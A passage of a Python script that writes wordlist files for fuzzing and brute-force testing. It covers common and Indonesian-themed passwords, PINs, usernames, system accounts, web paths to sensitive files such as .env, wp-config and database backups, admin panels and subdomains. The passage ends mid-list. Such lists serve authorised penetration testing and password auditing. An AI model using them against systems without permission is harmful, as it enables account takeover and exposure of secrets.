#!/usr/bin/env python3
"""Generate large wordlist files for fuzzing/brute-force testing."""

import os
import itertools

BASE = os.path.dirname(os.path.abspath(__file__))


def write_list(filename, items):
    path = os.path.join(BASE, filename)
    os.makedirs(os.path.dirname(path), exist_ok=True)
    seen = set()
    with open(path, 'w', encoding='ascii') as f:
        for item in items:
            item = str(item).strip()
            if item and item not in seen:
                seen.add(item)
                f.write(item + '\n')
    print(f"  {filename}: {len(seen)} entries")


# ──────────────────────────────────────────────
# 1. PASSWORDS  (5000+)
# ──────────────────────────────────────────────
def gen_passwords():
    items = []

    # Known top passwords (hardcoded ~200 well-known)
    top_passwords = [
        "123456", "password", "12345678", "qwerty", "123456789",
        "12345", "1234", "111111", "1234567", "sunshine",
        "qwerty123", "iloveyou", "princess", "admin", "welcome",
        "666666", "abc123", "football", "123123", "monkey",
        "654321", "!@#$%^&*", "charlie", "aa123456", "donald",
        "password1", "qwerty12345", "1234567890", "letmein", "baseball",
        "adobe123", "admin123", "master", "login", "hello",
        "shadow", "solo", "batman", "trustno1", "11111111",
        "samsung", "123654", "access", "passw0rd", "ashley",
        "michael", "ninja", "mustang", "dragon", "trustno1",
        "shadow", "master", "hunter", "robert", "jennifer",
        "harley", "ranger", "buster", "thomas", "tigger",
        "robin", "andrew", "jordan", "matthew", "daniel",
        "william", "george", "joseph", "joshua", "alexander",
        "oliver", "jack", "harry", "jacob", "charlie",
        "thomas", "oscar", "james", "william", "henry",
        "alfie", "samuel", "daniel", "leo", "ethan",
        "liam", "max", "logan", "lucas", "mason",
        "oliver", "aiden", "carter", "elijah", "gavin",
        "wyatt", "jayden", "caleb", "owen", "nathan",
        "austin", "dylan", "evan", "isaac", "luke",
        "brandon", "gabriel", "jackson", "julian", "kyle",
        "isaiah", "connor", "jason", "sean", "zachary",
        "adam", "brian", "chris", "david", "eric",
        "frank", "greg", "henry", "ivan", "justin",
        "kevin", "larry", "marc", "nick", "peter",
        "ryan", "steve", "tom", "victor", "walter",
        "albert", "bruce", "carl", "dennis", "edward",
        "floyd", "glenn", "howard", "jerry", "kenny",
        "lance", "mitchell", "nelson", "patrick", "raymond",
        "scott", "trevor", "ulysses", "vincent", "warren",
        "xavier", "anthony", "bobert", "cody", "douglas",
        "elvis", "franklin", "godfrey", "harold", "irving",
        "jermaine", "kurt", "lloyd", "marvin", "nolan",
        "orville", "philip", "quentin", "randall", "sidney",
        "tyson", "ulric", "vance", "wilbur", "xander",
        "yosef", "zane", "passwd", "iloveyou", "fuckme",
        "fuckyou", "bitch", "sex", "sexy", "hotstuff",
        "butterfly", "jordan23", "michael1", "andrew1", "hunter1",
        "ranger1", "buster1", "thomas1", "tigger1", "robert1",
        "amanda", "andrea", "angela", "anna", "ashley",
        "barbara", "betty", "carol", "cynthia", "deborah",
        "donna", "dorothy", "elizabeth", "emily", "emma",
        "heather", "helen", "jacqueline", "jane", "janet",
        "jessica", "jill", "joan", "joyce", "judy",
        "karen", "katherine", "kathleen", "kelly", "kimberly",
        "laura", "linda", "lisa", "lori", "lynn",
        "margaret", "maria", "marie", "marilyn", "mary",
        "megan", "michelle", "nancy", "nicole", "pamela",
        "patricia", "rebecca", "rose", "ruth", "sandra",
        "sara", "sharon", "shirley", "stephanie", "susan",
        "teresa", "tina", "virginia", "wendy", "yvonne",
        "austin", "beavis", "bigdog", "booger", "buddy",
        "buster", "butter", "cocoa", "cookie", "copper",
        "diesel", "fender", "ferrari", "fisher", "frankie",
        "gizmo", "golfer", "guitar", "gunner", "harley",
        "houndog", "iceberg", "irish", "jaguar", "jasmine",
        "jessie", "junior", "killer", "knight", "lucky",
        "maggie", "magnum", "midnight", "miller", "misty",
        "money", "morgan", "murphy", "naughty", "norton",
        "oliver", "oracle", "outlaw", "parker", "peanut",
        "pepper", "phantom", "phoenix", "player", "poohbear",
        "pumba", "pumpkin", "purple", "rabbit", "rainbow",
        "rebel", "reddog", "rocket", "rocky", "rosebud",
        "ruby", "samantha", "sammy", "scooby", "scooter",
        "shadow", "shamrock", "sierra", "silver", "simba",
        "skippy", "smokey", "snickers", "snowball", "soccer",
        "sparky", "spike", "spooky", "spot", "squeaky",
        "sugar", "sunny", "sweetie", "tazman", "taz",
        "teddy", "theking", "thunder", "tiger", "tigger",
        "tinker", "tootie", "trouble", "tucker", "twilight",
        "vincent", "wizard", "wolfie", "xerxes", "ziggy",
        "123456a", "123456b", "123456c", "123456d", "123456e",
        "112233", "123321", "121212", "123123", "12341234",
        "12345678910", "123456789a", "qwerty123456", "qwerty1",
        "qazwsx", "qwerty123456789", "1q2w3e4r", "1q2w3e4r5t",
        "12qwaszx", "zaq12wsx", "1qaz2wsx", "qweasd",
        "qwe123", "asd123", "zxc123", "qweqwe",
        "asdasd", "zxczxc", "pass123", "pass1234",
        "Passw0rd", "P@ssw0rd", "p@ssw0rd", "PASSWORD",
        "Password123", "password123", "Password1",
    ]
    items.extend(top_passwords)

    # Months + Years
    months = [
        "January", "February", "March", "April", "May", "June",
        "July", "August", "September", "October", "November", "December",
        "Jan", "Feb", "Mar", "Apr", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec",
    ]
    years = list(range(2018, 2030))
    for m in months:
        for y in years:
            items.append(f"{m}{y}")
            items.append(f"{m.lower()}{y}")

    # Seasons + Years
    seasons = ["Spring", "Summer", "Winter", "Autumn", "Fall"]
    for s in seasons:
        for y in years:
            items.append(f"{s}{y}")
            items.append(f"{s.lower()}{y}")

    # Keyboard patterns
    kb_patterns = [
        "qwerty", "asdfgh", "zxcvbn", "qwertyuiop", "asdfghjkl",
        "zxcvbnm", "1qaz2wsx", "qazwsx", "qweasd", "qwertz",
        "asdf", "zxcv", "qwertyuiop", "poiuytrewq", "lkjhgfdsa",
        "mnbvcxz", "qwerty123", "qwerty1", "qwerty12345",
        "1q2w3e4r", "1q2w3e4r5t", "12qwaszx", "zaq12wsx",
        "1qazxsw2", "qazxsw", "zaqxsw", "xsw2", "plmokn",
        "pl,okm", "tgbyhn", "tgbyhnujm", "yhnujm", "rfvedc",
        "edcrfv", "!@#$%^", "!@#$%^&*", "~!@#$%^&*",
    ]
    items.extend(kb_patterns)

    # Sports teams + numbers
    teams = [
        "liverpool", "chelsea", "arsenal", "manutd", "mancity",
        "barcelona", "realmadrid", "juventus", "acmilan", "intermilan",
        "bayern", "dortmund", "psg", "ajax", "celtic",
        "rangers", "galatasaray", "fenerbahce", "porto", "benfica",
        "yankees", "redsox", "cowboys", "patriots", "lakers",
        "warriors", "bulls", "celtics", "heat", "spurs",
        "tigers", "lions", "eagles", "hawks", "sharks",
    ]
    for t in teams:
        items.append(t)
        for n in [1, 7, 10, 11, 12, 23, 99, 123, 777]:
            items.append(f"{t}{n}")

    # Common names + numbers/symbols
    common_names = [
        "john", "james", "robert", "michael", "william", "david", "richard", "joseph",
        "thomas", "charles", "chris", "daniel", "matthew", "anthony", "mark", "donald",
        "steven", "paul", "andrew", "joshua", "kenneth", "kevin", "brian", "george",
        "timothy", "ronald", "edward", "jason", "jeffrey", "ryan", "jacob", "gary",
        "nicholas", "eric", "jonathan", "stephen", "larry", "justin", "scott", "brandon",
        "benjamin", "samuel", "raymond", "gregory", "frank", "alex", "patrick", "jack",
        "jessica", "ashley", "sarah", "jennifer", "amanda", "lisa", "emma", "olivia",
        "sophia", "isabella", "mia", "charlotte", "amelia", "harper", "evelyn", "abigail",
        "emily", "ella", "avery", "sofia", "camila", "aria", "scarllett", "victoria",
    ]
    suffixes = ["123", "1234", "12345", "123456", "1", "!", "@", "#", "7", "69"]
    for name in common_names:
        items.append(name)
        items.append(name.capitalize())
        for s in suffixes:
            items.append(f"{name}{s}")

    # Leetspeak variations
    leet_base = [
        ("password", "p@ssword"), ("password", "p@ssw0rd"),
        ("password", "p@$$w0rd"), ("password", "passw0rd"),
        ("password", "P@ssw0rd"), ("password", "P@$$w0rd"),
        ("password", "p@55w0rd"), ("password", "passw0rd1"),
        ("admin", "@dmin"), ("admin", "@dm1n"), ("admin", "adm1n"),
        ("admin", "@dmin123"), ("admin", "@dm1n123"),
        ("welcome", "w3lc0m3"), ("welcome", "w3lcome"),
        ("welcome", "welc0me"), ("welcome", "w3lc0m3!"),
        ("admin", "admin!"), ("admin", "admin@123"),
        ("password", "password!"), ("password", "password@123"),
        ("letmein", "l3tm31n"), ("letmein", "l3tmein"),
        ("master", "m@ster"), ("master", "m@st3r"),
        ("root", "r00t"), ("root", "r007"),
        ("access", "@ccess"), ("access", "acc3ss"),
        ("hunter", "hunt3r"), ("hunter", "hunt3r1"),
        ("shadow", "sh@dow"), ("shadow", "sh@d0w"),
    ]
    for _, leet in leet_base:
        items.append(leet)

    # 4-digit PINs 0000-9990 step 10 (1000 entries)
    for pin in range(0, 10000, 10):
        items.append(f"{pin:04d}")

    # Pet names + numbers
    pets = [
        "dog", "cat", "bird", "fish", "bunny", "hamster", "turtle", "parrot",
        "kitten", "puppy", "buddy", "max", "charlie", "rocky", "buster",
        "cooper", "tucker", "jack", "oliver", "sadie", "luna", "bella",
        "daisy", "lucy", "bailey", "molly", "lola", "sophie", "chloe",
        "coco", "ruby", "rosie", "milo", "leo", "simba", "tiger",
        "oreo", "shadow", "pepper", "mittens",
    ]
    for p in pets:
        items.append(p)
        for n in range(1, 11):
            items.append(f"{p}{n}")

    # Colors + numbers
    colors = ["red", "blue", "green", "black", "white", "yellow", "orange", "purple",
              "brown", "pink", "gray", "grey", "silver", "gold", "violet", "indigo",
              "maroon", "teal", "navy", "olive", "coral", "crimson", "cyan", "magenta",
              "tan", "plum", "blanco", "negro", "rosso", "azzurro", "verde", "giallo"]
    for c in colors:
        items.append(c)
        items.append(c.capitalize())
        for n in [1, 7, 12, 23, 42, 69, 77, 99, 100, 123, 456, 777, 1000, 2024]:
            items.append(f"{c}{n}")

    # Animals + numbers
    animals = [
        "tiger", "lion", "bear", "wolf", "fox", "eagle", "shark", "whale",
        "dolphin", "panda", "koala", "zebra", "giraffe", "elephant", "monkey",
        "gorilla", "leopard", "cheetah", "jaguar", "panther", "cougar", "lynx",
        "raccoon", "beaver", "otter", "badger", "weasel", "mongoose", "meerkat",
        "armadillo", "sloth", "antelope", "buffalo", "coyote", "deer", "moose",
        "elk", "horse", "pony", "donkey", "pig", "sheep", "goat", "cow", "bull",
        "chicken", "rooster", "duck", "goose", "swan", "crow", "raven",
    ]
    for a in animals:
        items.append(a)
        items.append(a.capitalize())
        for n in range(1, 10):
            items.append(f"{a}{n}")

    # Indonesian common patterns
    indo = [
        "indonesia", "indonesia123", "jakarta", "bandung", "surabaya",
        "admin123", "admin456", "admin789", "rahasia", "bismillah",
        "alhamdulillah", "merdeka", "merdeka45", "17agustus",
        "17agustus45", "pancasila", "pancasila1", "bhinneka",
        "bhinneka1", "garuda", "garuda123", "nusantara",
        "nusantara123", "bali", "bali123", "bali456",
        "yogyakarta", "jogja", "jogja123", "medan",
        "makassar", "manado", "palembang", "semarang",
        "denpasar", "malang", "solo", "samarinda",
        "pontianak", "aceh", "padang", "pekanbaru",
        "lampung", "bogor", "tangerang", "bekasi",
        "depok", "sukabumi", "tasikmalaya", "cirebon",
    ]
    items.extend(indo)

    # Number sequences
    number_seqs = [
        "123456", "1234567", "12345678", "123456789", "1234567890",
        "000000", "111111", "222222", "333333", "444444",
        "555555", "777777", "888888", "999999", "0000000",
        "1111111", "2222222", "3333333", "4444444", "5555555",
        "6666666", "7777777", "8888888", "9999999",
        "0123456", "12345678910", "54321", "987654", "987654321",
        "1000000", "2000000", "123000", "1230000",
        "1234", "12345", "12345678910",
    ]
    items.extend(number_seqs)

    # Date patterns
    months_num = [f"{i:02d}" for i in range(1, 13)]
    days = [f"{i:02d}" for i in range(1, 29)]
    years_short = ["20", "21", "22", "23", "24", "25", "26"]
    years_long = ["2020", "2021", "2022", "2023", "2024", "2025", "2026"]
    for m in months_num:
        for d in days[:10]:
            items.append(f"{d}{m}")
            items.append(f"{m}{d}")
        for y in years_long:
            items.append(f"{d}{m}{y}")
            items.append(f"{m}{d}{y}")
            items.append(f"{y}{m}{d}")

    # Words with common substitutions
    words = [
        "password", "admin", "root", "test", "guest",
        "access", "secure", "login", "system", "server",
        "network", "database", "backup", "master", "control",
        "office", "family", "friend", "school", "college",
        "university", "company", "corporate", "global", "portal",
    ]
    for w in words:
        items.append(f"{w}1")
        items.append(f"{w}123")
        items.append(f"{w}1234")
        items.append(f"{w}!")
        items.append(w.replace('a', '@').replace('e', '3').replace('o', '0'))
        items.append(w.replace('a', '@').replace('e', '3').replace('o', '0') + "123")
        items.append(w.upper())
        items.append(w.upper() + "123")
        items.append(w.capitalize())
        items.append(f"{w}2024")
        items.append(f"{w}2025")

    # Random common other passwords
    others = [
        "trustno1", "trustn01", "letmein", "letmein123",
        "welcome1", "welcome123", "welcome!",
        "changeme", "changeme123", "changeme!",
        "default", "default123", "default!",
        "temp1234", "temp!@#$", "temp123",
        "secret", "secret123", "secret!",
        "passwd123", "passwd1234",
        "pwd123", "pwd1234", "pwd!",
        "qwerty123456", "qwerty1234567",
        "zaqxsw", "xsw2", "xsw21qaz",
        "zzzzzz", "xxxxxx", "cccccc",
        "vvvvvv", "bbbbbb", "nnnnnn",
        "mmmmmm", "aaaaaa", "ssssss",
        "qwerty123!@#", "qwerty123@#",
    ]
    items.extend(others)

    return items


# ──────────────────────────────────────────────
# 2. USERNAMES  (2000+)
# ──────────────────────────────────────────────
def gen_usernames():
    items = []

    # Top common usernames
    top_usernames = [
        "admin", "root", "user", "test", "guest",
        "administrator", "admin123", "super", "manager", "support",
        "webmaster", "info", "contact", "sales", "office",
        "help", "sysadmin", "postmaster", "hostmaster", "mail",
        "ftp", "nobody", "oracle", "mysql", "postgres",
        "sa", "backup", "demo", "operator", "service",
        "admin1", "admin2", "admin3", "server", "secure",
        "master", "control", "panel", "studio", "dev",
        "api", "web", "app", "db", "data",
        "cloud", "vpn", "proxy", "gateway", "firewall",
        "monitor", "status", "alerts", "logs", "audit",
        "admin_", "root_", "test_", "temp", "temporary",
        "default", "public", "private", "internal", "external",
        "local", "remote", "primary", "secondary", "main",
        "stage", "staging", "prod", "production", "develop",
        "testing", "uat", "qa", "sqa", "cit",
        "git", "svn", "cvs", "hg", "jira",
        "confluence", "wiki", "doc", "docs", "helpdesk",
        "ticket", "tickets", "support", "feedback", "contact",
        "about", "company", "team", "staff", "employee",
        "hr", "humanresources", "payroll", "finance", "accounting",
        "legal", "marketing", "sales", "service", "product",
        "engineering", "it", "infra", "infrastructure", "security",
        "ops", "operations", "analytics", "reports", "reporting",
        "billing", "invoice", "orders", "shipping", "returns",
        "wholesale", "retail", "distributor", "vendor", "partner",
    ]
    items.extend(top_usernames)

    # Common first names (100+)
    first_names = [
        "john", "james", "robert", "michael", "william", "david", "richard", "joseph",
        "thomas", "charles", "chris", "daniel", "matthew", "anthony", "mark", "donald",
        "steven", "paul", "andrew", "joshua", "kenneth", "kevin", "brian", "george",
        "timothy", "ronald", "edward", "jason", "jeffrey", "ryan", "jacob", "gary",
        "nicholas", "eric", "jonathan", "stephen", "larry", "justin", "scott", "brandon",
        "benjamin", "samuel", "raymond", "gregory", "frank", "alex", "patrick", "jack",
        "dennis", "jerry", "tyler", "aaron", "jose", "nathan", "henry", "douglas",
        "peter", "adam", "nathaniel", "zachary", "kyle", "walter", "harold", "carl",
        "jeremy", "keith", "roger", "gerald", "ethan", "arthur", "lawrence", "terry",
        "sean", "austin", "carlos", "bryan", "juan", "jesse", "jordan", "billy",
        "bruce", "danny", "ralph", "roy", "wayne", "eugene", "randy", "vincent",
        "philip", "craig", "howard", "alan", "christian", "glenn", "kurt", "joe",
        "mike", "steve", "tom", "dick", "harry", "luke", "oliver", "liam",
        "jessica", "ashley", "sarah", "jennifer", "amanda", "lisa", "emma", "olivia",
        "sophia", "isabella", "mia", "charlotte", "amelia", "harper", "evelyn", "abigail",
        "emily", "ella", "avery", "sofia", "camila", "aria", "victoria",
        "elizabeth", "mary", "patricia", "barbara", "nancy", "karen", "betty", "helen",
        "sandra", "donna", "carol", "ruth", "sharon", "michelle", "laura", "kimberly",
        "deborah", "cynthia", "angela", "melissa", "brenda", "amy", "anna", "rebecca",
        "virginia", "kathleen", "pamela", "martha", "debra", "amanda", "stephanie",
    ]
    items.extend(first_names)
    items.extend([n.capitalize() for n in first_names])

    # Indonesian names
    indo_names = [
        "agung", "bambang", "cahyono", "dwi", "eko", "fajar", "gunawan",
        "hari", "ibnu", "joko", "kurniawan", "lukman", "mulyono", "nugroho",
        "prayogo", "rudi", "sigit", "tri", "utomo", "wahyu", "yulianto",
        "zainal", "sari", "dewi", "kartika", "ratna", "sri", "utami",
        "ningsih", "handayani", "pratiwi", "wulandari", "susanti", "hermawan",
        "prasetyo", "saputra", "setiawan", "wibowo", "widodo", "susilo",
    ]
    items.extend(indo_names)

    # admin + numbers: admin1 through admin999
    for i in range(1, 1000):
        items.append(f"admin{i}")

    # Service names
    services = [
        "ftp", "smtp", "pop3", "imap", "ssh", "telnet", "rdp", "vnc",
        "mysql", "mariadb", "postgresql", "postgres", "mongodb", "redis",
        "memcached", "elasticsearch", "logstash", "kibana", "rabbitmq",
        "kafka", "zookeeper", "consul", "etcd", "vault", "jenkins",
        "gitlab", "github", "bitbucket", "nexus", "artifactory",
        "docker", "kubernetes", "k8s", "swarm", "nomad",
        "nginx", "apache", "tomcat", "jboss", "wildfly",
        "iis", "caddy", "traefik", "haproxy", "envoy",
    ]
    items.extend(services)

    # admin + domain patterns
    domains = [
        "localhost", "example.com", "admin.com", "company.com",
        "domain.com", "server.local", "internal.net",
        "corp.net", "enterprise.com", "business.com",
    ]
    for d in domains:
        items.append(f"admin@{d}")
        items.append(f"root@{d}")
        items.append(f"administrator@{d}")

    # System accounts
    system = [
        "daemon", "bin", "sys", "sync", "games", "man", "lp",
        "mail", "news", "uucp", "proxy", "www-data", "backup",
        "list", "irc", "gnats", "nobody", "systemd-network",
        "systemd-resolve", "messagebus", "sshd", "mysql", "postgres",
        "redis", "mongodb", "rabbitmq", "docker", "jenkins", "gitlab",
        "nginx", "apache", "www", "web", "deploy", "appuser",
        "svc", "svc-ops", "svc-monitor", "svc-backup",
    ]
    items.extend(system)

    # Numbered variations of common names
    for name in first_names[:50]:
        for i in [1, 2, 3, 7, 10, 11, 12, 13, 21, 23, 42, 69, 77, 99, 100, 111, 123, 777, 1000, 2024]:
            items.append(f"{name}{i}")

    # More username patterns
    patterns = [
        "user", "user1", "user123", "abc", "xyz", "alpha", "beta", "gamma",
        "delta", "epsilon", "zeta", "eta", "theta", "iota", "kappa",
        "lambda", "mu", "nu", "xi", "omicron", "pi", "rho", "sigma",
        "tau", "upsilon", "phi", "chi", "psi", "omega",
    ]
    items.extend(patterns)

    return items


# ──────────────────────────────────────────────
# 3. DIRECTORIES  (1000+)
# ──────────────────────────────────────────────
def gen_directories():
    items = []

    # Common web paths
    web_paths = [
        "admin", "login", "wp-admin", "administrator", "backup", "test", "dev",
        "api", "config", "uploads", "css", "js", "images", "img",
        "assets", "static", "public", "private", "tmp", "temp", "logs",
        "cache", "db", "database", "sql", "phpmyadmin", "panel", "cpanel",
        "dashboard", "user", "users", "download", "files", "server", "status",
        "help", "doc", "docs", "documentation", "readme", "changelog",
        "license", "about", "contact", "index", "home", "main", "page",
        "error", "errors", "404", "403", "500", "redirect", "robots",
        "sitemap", "sitemap.xml", "crossdomain.xml", ".htaccess", ".git",
        ".env", ".svn", ".DS_Store", "vendor", "node_modules", "bower_components",
        "src", "dist", "build", "release", "debug", "deploy",
        "install", "setup", "configure", "config.php", "configuration",
        "data", "resources", "res", "content", "includes", "inc",
        "classes", "class", "lib", "library", "functions", "func",
        "templates", "template", "views", "view", "layouts", "layout",
        "modules", "module", "plugins", "plugin", "themes", "theme",
        "widgets", "widget", "blocks", "block", "forms", "form",
        "handlers", "handler", "controllers", "controller", "actions", "action",
        "models", "model", "entity", "repositories", "repository",
        "migrations", "seeds", "factories", "tests", "spec",
        "swagger", "api-docs", "api/v1", "api/v2", "api/v3",
        "rest", "soap", "graphql", "websocket", "ws",
        "v1", "v2", "v3", "beta", "alpha", "stage",
        "production", "development", "staging", "testing",
        "old", "new", "archive", "archived", "history",
        "secure", "ssl", "https", "cert", "certs", "keys",
        "auth", "authenticate", "authorize", "oauth", "oauth2",
        "callback", "webhook", "webhooks", "integration", "integrations",
    ]
    items.extend(web_paths)

    # File extensions appended to common paths
    exts = [".php", ".asp", ".aspx", ".txt", ".bak", ".old", ".zip",
            ".tar.gz", ".sql", ".json", ".xml", ".yml", ".yaml",
            ".ini", ".conf", ".config", ".inc", ".save", ".swp",
            ".sav", ".orig", ".copy", ".backup", ".log", ".tmp",
            ".db", ".sqlite", ".mdb", ".accdb"]
    base_files = ["backup", "db_backup", "database", "config", "configuration",
                  "admin", "login", "index", "default", "main", "home",
                  "test", "dump", "export", "import", "data", "settings",
                  "passwd", "password", "users", "accounts", "credentials",
                  ".htaccess", ".env", "wp-config", "global", "local",
                  "web", "app", "server", "connection", "conn"]
    for bf in base_files:
        items.append(bf)
        for ext in exts:
            items.append(f"{bf}{ext}")

    # CMS paths
    cms_paths = [
        # WordPress
        "wp-content", "wp-includes", "wp-admin", "wp-login", "wp-config",
        "wp-config.php", "wp-load.php", "wp-cron.php", "wp-activate",
        "wp-signup", "wp-trackback", "wp-comments-post", "wp-links-opml",
        "wp-mail", "wp-settings", "wp-app", "xmlrpc.php", "wp-json",
        # Joomla
        "administrator", "components", "modules", "plugins", "templates",
        "language", "libraries", "media", "cache", "cli",
        "includes", "layouts", "tmp", "logs",
        # Drupal
        "core", "modules", "profiles", "sites", "themes",
        "misc", "scripts", "includes",
        # Magento
        "skin", "app", "lib", "var", "media", "js",
        "downloader", "pkginfo", "shell",
        # Laravel
        "artisan", "storage", "bootstrap", "resources", "routes",
        # Symfony
        "var", "vendor", "bin", "src",
        # Django
        "staticfiles", "mediafiles",
        # Other CMS
        "cms", "adminpanel", "admin-panel", "admin_area",
        "administrator", "backend", "backoffice", "controlpanel",
        "cp", "cpanel", "whm", "webmail", "webdisk",
        "phpmyadmin", "phppgadmin", "adminer", "mysqladmin",
        "pma", "myadmin", "sqladmin", "dbadmin",
    ]
    items.extend(cms_paths)

    # API endpoints
    api_paths = [
        "api", "api/v1", "api/v2", "api/v3", "api/v4",
        "api/v1.1", "api/v2.1", "api/latest",
        "api/rest", "api/graphql", "api/soap",
        "rest", "rest/v1", "rest/v2",
        "graphql", "graphiql", "gql",
        "swagger", "swagger-ui", "swagger-ui.html",
        "swagger.json", "swagger.yaml", "swagger.yml",
        "api-docs", "api-docs/v1",
        "openapi.json", "openapi.yaml",
        "docs/api", "docs/rest",
        "api/private", "api/public", "api/internal", "api/external",
        "api/auth", "api/oauth", "api/token",
        "api/user", "api/users", "api/admin",
        "api/health", "api/status", "api/version",
        "api/metrics", "api/monitor", "api/info",
        "api/config", "api/settings",
        "api/search", "api/query", "api/data",
        "api/upload", "api/download", "api/files",
        "api/webhook", "api/callback",
    ]
    items.extend(api_paths)

    # Backup files
    backup_paths = [
        "backup", "backups", "db_backup", "database_backup",
        "backup_2020", "backup_2021", "backup_2022", "backup_2023",
        "backup_2024", "backup_2025", "backup_old", "backup_new",
        "backup_current", "backup_latest", "backup_full",
        "backup_inc", "backup_incremental", "backup_diff",
        "db_dump", "database_dump", "mysqldump", "pg_dump",
        "dump.sql", "dump.psql", "backup.sql",
        "backup.tar", "backup.tar.gz", "backup.zip",
        "backup.rar", "backup.7z", "backup.db",
        "backup.sqlite", "backup.mdb",
        "old_backup", "prev_backup", "previous_backup",
        "backup-2020", "backup-2021", "backup-2022",
        "backup-2023", "backup-2024", "backup-2025",
    ]
    items.extend(backup_paths)

    # Admin panels
    admin_paths = [
        "admin", "admin/", "admin.php", "admin.asp", "admin.aspx",
        "administrator", "administrator/", "administrator.php",
        "adminpanel", "admin-panel", "admin_panel", "adminPanel",
        "admin_area", "adminarea", "admin_area.php",
        "admin1", "admin2", "admin123",
        "controlpanel", "control-panel", "control_panel",
        "cp", "cpanel", "whm",
        "panel", "panels", "dashboard",
        "backend", "backoffice", "back-office", "back_office",
        "manage", "manager", "management",
        "adm", "adms", "admin/login",
        "admin/index", "admin/home", "admin/dashboard",
        "superadmin", "super_admin", "super-admin",
    ]
    items.extend(admin_paths)

    # More web paths
    more_paths = [
        "shell", "cmd", "command", "exec", "eval",
        "phpinfo", "php_info", "info", "info.php",
        "test.php", "test.asp", "test.aspx",
        "upload", "uploads", "uploaded", "file", "files",
        "download", "downloads", "download_file",
        "export", "import", "import_export",
        "mail", "email", "emails", "message",
        "inbox", "outbox", "sent", "spam",
        "calendar", "cal", "event", "events",
        "news", "blog", "article", "articles",
        "forum", "forums", "board", "boards",
        "shop", "store", "cart", "checkout",
        "product", "products", "catalog", "category", "categories",
        "search", "browse", "listing", "list",
        "profile", "profiles", "account", "accounts",
        "register", "registration", "signup", "sign-up",
        "password", "passwd", "forgot", "reset",
        "session", "sessions", "token", "tokens",
        "rss", "feed", "feeds", "atom",
        "track", "tracking", "trace", "tracing",
        "monitor", "monitoring", "watch", "watcher",
        "audit", "audits", "auditing",
        "load", "loader", "loading",
    ]
    items.extend(more_paths)

    return items


# ──────────────────────────────────────────────
# 4. SUBDOMAINS  (1000+)
# ──────────────────────────────────────────────
def gen_subdomains():
    items = []

    # Common subdomains
    common_subs = [
        "www", "mail", "admin", "blog", "dev", "test", "api", "cdn",
        "app", "web", "portal", "secure", "vpn", "remote", "support",
        "m", "mobile", "shop", "store", "beta", "stage", "staging",
        "demo", "forum", "community", "wiki", "help", "docs",
        "status", "queue", "ftp", "ssh", "dns", "mail2",
        "webmail", "webdisk", "cp", "cpanel", "whm",
        "direct", "phpmyadmin", "mysql", "adminer",
        "gitlab", "jenkins", "jira", "confluence",
        "grafana", "prometheus", "kibana", "elastic",
        "elasticsearch", "logstash", "database", "db",
        "archive", "backup", "files", "uploads", "download",
        "media", "static", "assets", "img", "css", "js",
        "sdk", "api-docs", "swagger", "graphql", "rest", "soap",
        "v1", "v2", "v3", "auth", "login", "signup", "register",
        "account", "user", "users", "profile", "settings", "config",
        "configuration", "server", "node", "manager", "management",
        "monitor", "monitoring", "alert", "alerts", "notification",
        "platform", "gateway", "proxy", "socket", "chat",
        "video", "audio", "stream", "live", "news", "press",
        "partner", "partners", "client", "clients",
        "internal", "external", "corp", "office",
        "owa", "exchange", "outlook", "webaccess",
        "autodiscover", "lync", "skype", "teams",
        "zoom", "slack", "discord", "meet",
        "analytics", "tracker", "stats", "statistics",
        "reports", "reporting", "dashboard", "dash",
        "my", "myaccount", "mysite", "mypage",
        "new", "old", "current", "latest",
        "primary", "secondary", "main", "fallback",
        "local", "localhost", "devops", "ops",
        "ci", "cd", "build", "release", "deploy",
        "docker", "k8s", "kubernetes", "cluster",
        "console", "terminal", "ssh", "bastion",
        "jump", "jumpbox", "jump-host", "proxy",
        "loadbalancer", "lb", "ha", "cluster",
        "config", "conf", "puppet", "chef", "ansible",
        "salt", "saltstack", "terraform",
        "nexus", "artifactory", "registry",
        "npm", "pypi", "rubygems", "packages",
        "repo", "repos", "repository", "repositories",
        "mirror", "cache", "caching",
        "cdn", "static", "assets", "media",
        "upload", "download", "files", "file",
        "img", "images", "pic", "photos",
        "video", "videos", "audio", "music",
        "podcast", "podcasts", "streaming",
        "api-gateway", "api-gw", "gw",
        "service", "services", "micro", "microservices",
        "soa", "esb", "broker", "queue",
        "pubsub", "events", "eventbus",
        "search", "es", "solr", "sphinx",
        "cron", "scheduler", "task", "tasks",
        "worker", "workers", "job", "jobs",
        "mailgun", "sendgrid", "mailchimp",
        "smtp", "imap", "pop3", "smtp-relay",
        "mx", "mx1", "mx2", "mx3",
        "ns1", "ns2", "ns3", "dns1", "dns2",
        "cname", "alias", "redirect",
    ]
    items.extend(common_subs)

    # Cloud services
    cloud = [
        "aws", "s3", "s3-bucket", "cloud", "cloudfront",
        "ec2", "rds", "elb", "lambda", "sqs",
        "azure", "azurewebsites", "azure-api", "azure-blob",
        "gcp", "googlecloud", "appspot", "storage", "bucket",
        "digitalocean", "do", "docean",
        "heroku", "herokuapp", "firebase", "firestore",
        "cloudflare", "cf", "cf-edge",
        "fastly", "akamai", "edge", "edgecast",
    ]
    items.extend(cloud)

    # Environment names
    envs = [
        "dev", "development", "dev1", "dev2", "dev3",
        "test", "testing", "test1", "test2", "test3",
        "qa", "qa1", "qa2", "sqa", "staging", "stage",
        "stg", "stg1", "stg2", "preprod", "pre-production",
        "prod", "production", "prod1", "prod2",
        "uat", "cit", "sit", "e2e", "integration",
        "sandbox", "sand", "playground", "lab",
        "demo", "trial", "eval", "evaluation",
        "review", "review-app", "preview",
    ]
    items.extend(envs)

    # Server roles
    roles = [
        "db", "database", "sql", "mysql", "pgsql", "mongodb", "redis",
        "web", "app", "application", "api", "rest", "soap",
        "cdn", "static", "assets", "media", "files", "uploads",
        "cache", "memcache", "memcached", "varnish",
        "lb", "loadbalancer", "load-balancer", "ha", "ha-proxy",
        "proxy", "reverse-proxy", "forward-proxy",
        "monitor", "monitoring", "nagios", "zabbix", "icinga",
        "log", "logs", "logging", "syslog", "rsyslog",
        "mail", "smtp", "imap", "pop3", "mx",
        "dns", "ns", "nameserver", "bind",
        "ntp", "dhcp", "ldap", "radius",
        "auth", "authentication", "ldap", "ad",
        "fs", "fileserver", "nfs", "samba",
        "ci", "cd", "jenkins", "gitlab-ci", "circleci",
        "backup", "backups", "bacula", "rsync",
        "svn", "git", "vcs", "scm",
    ]
    items.extend(roles)

    # Monitoring tools
    monitoring = [
        "grafana", "prometheus", "prom", "alertmanager",
        "kibana", "elastic", "elasticsearch", "logstash",
        "jenkins", "gitlab", "jira", "confluence",
